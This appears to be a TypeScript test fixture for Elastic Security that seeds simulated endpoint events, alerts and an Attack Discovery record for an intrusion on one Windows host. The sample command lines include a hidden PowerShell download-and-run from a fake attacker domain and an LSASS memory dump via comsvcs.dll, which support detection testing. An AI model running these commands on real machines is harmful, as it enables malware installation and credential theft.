/*
 * Copyright Elasticsearch B.V. and/or licensed to Elasticsearch B.V. under one
 * or more contributor license agreements. Licensed under the Elastic License
 * 2.0; you may not use this file except in compliance with the Elastic License
 * 2.0.
 */

import { createHash, randomUUID } from 'crypto';

/** The host with the attack, and a second one with ordinary activity that no proposal may name. */
export const ATTACK_HOST = 'HR-LT-0233';
export const OTHER_HOST = 'ENG-WS-0912';

export const KI_INDEX = 'ai-index-idx-security-investigations';
export const attackDiscoveryAlertsAlias = (spaceId: string): string =>
  `.alerts-security.attack.discovery.alerts-${spaceId}`;
export const detectionAlertsAlias = (spaceId: string): string =>
  `.alerts-security.alerts-${spaceId}`;

type Category = 'process' | 'network' | 'file' | 'registry';

export interface SeedDocument {
  index: string;
  id: string;
  document: Record<string, unknown>;
}

interface Proc {
  name: string;
  executable: string;
  pid: number;
  commandLine: string;
  parent: ParentKey;
}

type ParentKey = 'explorer' | 'wscript' | 'powershell' | 'implant' | 'editor';

const USER = 'a.nowak';
const HOME = `C:\\Users\\${USER}`;
const SYSTEM32 = 'C:\\Windows\\System32';
const AGENT_EXE = `${HOME}\\AppData\\Roaming\\AdobeUpdate\\AcroSvc.exe`;
const SCRIPT = `${HOME}\\Downloads\\Payroll_December.js`;
const DUMP = `${HOME}\\AppData\\Local\\Temp\\lsa.dmp`;
const REMOTE = { ip: '185.212.47.19', domain: 'static-cdn-adobe.net' };
const RUN_KEY =
  'HKEY_USERS\\S-1-5-21-1004336348-1177238915-682003330-1187\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\AcroSvc';

const PROCS = {
  // Only ever a parent: it starts no event of its own here.
  explorer: {
    name: 'explorer.exe',
    executable: 'C:\\Windows\\explorer.exe',
    pid: 2816,
    commandLine: 'C:\\Windows\\Explorer.EXE',
  },
  browser: {
    name: 'msedge.exe',
    executable: 'C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe',
    pid: 3904,
    commandLine: '"C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe"',
    parent: 'explorer',
  },
  wscript: {
    name: 'wscript.exe',
    executable: `${SYSTEM32}\\wscript.exe`,
    pid: 4816,
    commandLine: `"${SYSTEM32}\\wscript.exe" "${SCRIPT}"`,
    parent: 'explorer',
  },
  powershell: {
    name: 'powershell.exe',
    executable: `${SYSTEM32}\\WindowsPowerShell\\v1.0\\powershell.exe`,
    pid: 6932,
    commandLine: `powershell.exe -nop -w hidden -c "iwr https://${REMOTE.domain}/u/acro.dat -OutFile ${AGENT_EXE}; Start-Process ${AGENT_EXE}"`,
    parent: 'wscript',
  },
  implant: {
    name: 'AcroSvc.exe',
    executable: AGENT_EXE,
    pid: 7284,
    commandLine: AGENT_EXE,
    parent: 'powershell',
  },
  dump: {
    name: 'rundll32.exe',
    executable: `${SYSTEM32}\\rundll32.exe`,
    pid: 7620,
    commandLine: `rundll32.exe ${SYSTEM32}\\comsvcs.dll, MiniDump 712 ${DUMP} full`,
    parent: 'implant',
  },
  editor: {
    name: 'Code.exe',
    executable: 'C:\\Program Files\\Microsoft VS Code\\Code.exe',
    pid: 5108,
    commandLine: '"C:\\Program Files\\Microsoft VS Code\\Code.exe"',
    parent: 'explorer',
  },
  git: {
    name: 'git.exe',
    executable: 'C:\\Program Files\\Git\\cmd\\git.exe',
    pid: 5544,
    commandLine: 'git.exe fetch origin',
    parent: 'editor',
  },
} satisfies Record<string, Proc | Omit<Proc, 'parent'>>;

const sha256 = (value: string): string => createHash('sha256').update(value).digest('hex');

export interface J2bSeed {
  agentIds: { attack: string; other: string };
  attackDiscoveryAlertId: string;
  attackDiscoveryId: string;
  reviewExecutionId: string;
  investigationTitle: string;
  /** What an action may select on the attacked host. */
  attackProcesses: { pids: number[]; entityIds: string[] };
  /** Endpoint events, by their data stream. */
  events: SeedDocument[];
  detectionAlerts: (spaceId: string) => SeedDocument[];
  attackDiscoveryAlert: (spaceId: string) => SeedDocument;
  knowledgeIndicator: (args: { spaceId: string; investigationId: string }) => SeedDocument;
}

/**
 * The J2b incident as a real model reads it: an attack on one host, still beaconing, told by
 * Defend telemetry, the alerts an Attack Discovery cites and the pending handoff indicator.
 */
export const j2bSeed = (runId: string = randomUUID(), now = new Date()): J2bSeed => {
  const agentIds = { attack: randomUUID(), other: randomUUID() };
  const at = (minutesAgo: number) => new Date(now.getTime() - minutesAgo * 60_000).toISOString();
  const hostFields = (name: string, agentId: string) => ({
    'host.name': name,
    'host.id': sha256(name).slice(0, 32),
    'host.os.type': 'windows',
    'agent.id': agentId,
    'agent.type': 'endpoint',
  });
  const entityId = (host: string, pid: number) => sha256(`${runId}:${host}:${pid}`).slice(0, 40);
  const processFields = (host: string, user: string, proc: Proc) => ({
    'process.name': proc.name,
    'process.executable': proc.executable,
    'process.pid': proc.pid,
    'process.command_line': proc.commandLine,
    'process.entity_id': entityId(host, proc.pid),
    'process.hash.sha256': sha256(proc.executable),
    'process.parent.name': PROCS[proc.parent].name,
    'process.parent.executable': PROCS[proc.parent].executable,
    'process.parent.pid': PROCS[proc.parent].pid,
    'process.parent.command_line': PROCS[proc.parent].commandLine,
    'process.parent.entity_id': entityId(host, PROCS[proc.parent].pid),
    'user.name': user,
  });

  let sequence = 0;
  const eventOn =
    (host: string, agentId: string, user: string) =>
    (
      category: Category,
      minutesAgo: number,
      proc: Proc,
      action: string,
      extra: Record<string, unknown> = {}
    ): SeedDocument => ({
      index: `logs-endpoint.events.${category}-default`,
      id: `${runId}-${sequence++}`,
      document: {
        ...hostFields(host, agentId),
        ...processFields(host, user, proc),
        ...extra,
        '@timestamp': at(minutesAgo),
        'event.action': action,
        'event.kind': 'event',
        'event.module': 'endpoint',
        'event.dataset': `endpoint.events.${category}`,
        'event.category': [category],
      },
    });
  const attack = eventOn(ATTACK_HOST, agentIds.attack, USER);
  const ordinary = eventOn(OTHER_HOST, agentIds.other, 'p.lis');
  const connection = {
    'destination.ip': REMOTE.ip,
    'destination.domain': REMOTE.domain,
    'destination.port': 443,
    'network.direction': 'egress',
  };

  const events = [
    attack('file', 34, PROCS.browser, 'creation', { 'file.path': SCRIPT }),
    attack('process', 33, PROCS.wscript, 'start'),
    attack('process', 32, PROCS.powershell, 'start'),
    attack('network', 32, PROCS.powershell, 'connection_attempted', connection),
    attack('file', 31, PROCS.powershell, 'creation', { 'file.path': AGENT_EXE }),
    attack('process', 31, PROCS.implant, 'start'),
    attack('registry', 29, PROCS.implant, 'modification', {
      'registry.path': RUN_KEY,
      'registry.value': 'AcroSvc',
    }),
    attack('process', 24, PROCS.dump, 'start'),
    attack('file', 24, PROCS.dump, 'creation', { 'file.path': DUMP }),
    ...[30, 22, 16, 10, 5, 1].map((minutesAgo) =>
      attack('network', minutesAgo, PROCS.implant, 'connection_attempted', connection)
    ),
    ordinary('process', 40, PROCS.editor, 'start'),
    ordinary('process', 27, PROCS.git, 'start'),
    ordinary('network', 27, PROCS.git, 'connection_attempted', {
      'destination.ip': '140.82.121.3',
      'destination.domain': 'github.com',
      'destination.port': 443,
    }),
    ordinary('file', 12, PROCS.editor, 'creation', {
      'file.path': 'C:\\Users\\p.lis\\src\\api\\notes.md',
    }),
  ];

  const alerts = [
    {
      id: sha256(`${runId}:alert-script`),
      minutesAgo: 32,
      rule: 'Windows Script Host Spawned PowerShell',
      severity: 'high',
      riskScore: 73,
      proc: PROCS.powershell,
      reason: 'wscript.exe started a hidden PowerShell command that downloads a program',
    },
    {
      id: sha256(`${runId}:alert-dump`),
      minutesAgo: 24,
      rule: 'LSASS Memory Dump via comsvcs.dll',
      severity: 'critical',
      riskScore: 91,
      proc: PROCS.dump,
      reason: 'rundll32.exe wrote a memory dump of lsass.exe',
    },
  ];
  const signal = (spaceId: string, id: string, timestamp: string) => ({
    '@timestamp': timestamp,
    'event.kind': 'signal',
    'kibana.alert.uuid': id,
    'kibana.alert.status': 'active',
    'kibana.alert.workflow_status': 'open',
    'kibana.alert.original_time': timestamp,
    'kibana.space_ids': [spaceId],
    'host.name': ATTACK_HOST,
  });

  const attackDiscoveryId = randomUUID();
  const attackDiscoveryAlertId = sha256(`${runId}:attack-discovery`);
  const reviewExecutionId = randomUUID();

  const attacked = events.filter(({ document }) => document['agent.id'] === agentIds.attack);
  const distinct = (field: string) => [...new Set(attacked.map(({ document }) => document[field]))];

  return {
    attackProcesses: {
      pids: distinct('process.pid').map(Number),
      entityIds: distinct('process.entity_id').map(String),
    },
    agentIds,
    attackDiscoveryAlertId,
    attackDiscoveryId,
    reviewExecutionId,
    investigationTitle: `Script execution and credential access on ${ATTACK_HOST}`,
    events,
    detectionAlerts: (spaceId) =>
      alerts.map((alert) => ({
        index: detectionAlertsAlias(spaceId),
        id: alert.id,
        document: {
          ...signal(spaceId, alert.id, at(alert.minutesAgo)),
          ...hostFields(ATTACK_HOST, agentIds.attack),
          ...processFields(ATTACK_HOST, USER, alert.proc),
          'kibana.alert.rule.name': alert.rule,
          'kibana.alert.severity': alert.severity,
          'kibana.alert.risk_score': alert.riskScore,
          'kibana.alert.reason': alert.reason,
        },
      })),
    attackDiscoveryAlert: (spaceId) => ({
      index: attackDiscoveryAlertsAlias(spaceId),
      id: attackDiscoveryAlertId,
      document: {
        ...signal(spaceId, attackDiscoveryAlertId, at(24)),
        'kibana.alert.rule.name': 'Attack Discovery',
        'kibana.alert.rule.rule_type_id': 'attack-discovery',
        'kibana.alert.severity': 'critical',
        'kibana.alert.attack_discovery.alert_ids': alerts.map(({ id }) => id),
        'kibana.alert.attack_discovery.title': `Script download and credential access on ${ATTACK_HOST}`,
        'kibana.alert.attack_discovery.title_with_replacements': `Script download and credential access on ${ATTACK_HOST}`,
        'kibana.alert.attack_discovery.summary_markdown': `A script opened by ${USER} downloaded a program that reached an external address and dumped LSASS memory.`,
        'kibana.alert.attack_discovery.summary_markdown_with_replacements': `A script opened by ${USER} downloaded a program that reached an external address and dumped LSASS memory.`,
        'kibana.alert.attack_discovery.details_markdown': `wscript.exe ran a script from the Downloads folder, which started PowerShell to download ${PROCS.implant.name} from ${REMOTE.domain}. rundll32.exe then wrote a memory dump of lsass.exe.`,
        'kibana.alert.attack_discovery.details_markdown_with_replacements': `wscript.exe ran a script from the Downloads folder, which started PowerShell to download ${PROCS.implant.name} from ${REMOTE.domain}. rundll32.exe then wrote a memory dump of lsass.exe.`,
      },
    }),
    knowledgeIndicator: ({ spaceId, investigationId }) => {
      const id = `analyze-endpoint-${attackDiscoveryId}`;
      const timestamp = now.toISOString();
      return {
        index: KI_INDEX,
        id,
        document: {
          '@timestamp': timestamp,
          updated_at: timestamp,
          id,
          type: 'security.analyze_endpoint',
          title: `Forensics handoff for Attack Discovery ${attackDiscoveryId}`,
          description: `Handed to Forensics Watch by review ${reviewExecutionId}.`,
          tags: ['consumer:forensics', 'watch:floor'],
          attributes: {
            status: 'pending',
            producer: 'alertzero.ad_review.handoff_to_forensics.v1',
            watch_id: 'floor',
            attack_discovery_alert_id: attackDiscoveryAlertId,
            investigation_id: investigationId,
            space_id: spaceId,
            classification: 'true_positive',
            workflow_execution_id: reviewExecutionId,
          },
        },
      };
    },
  };
};
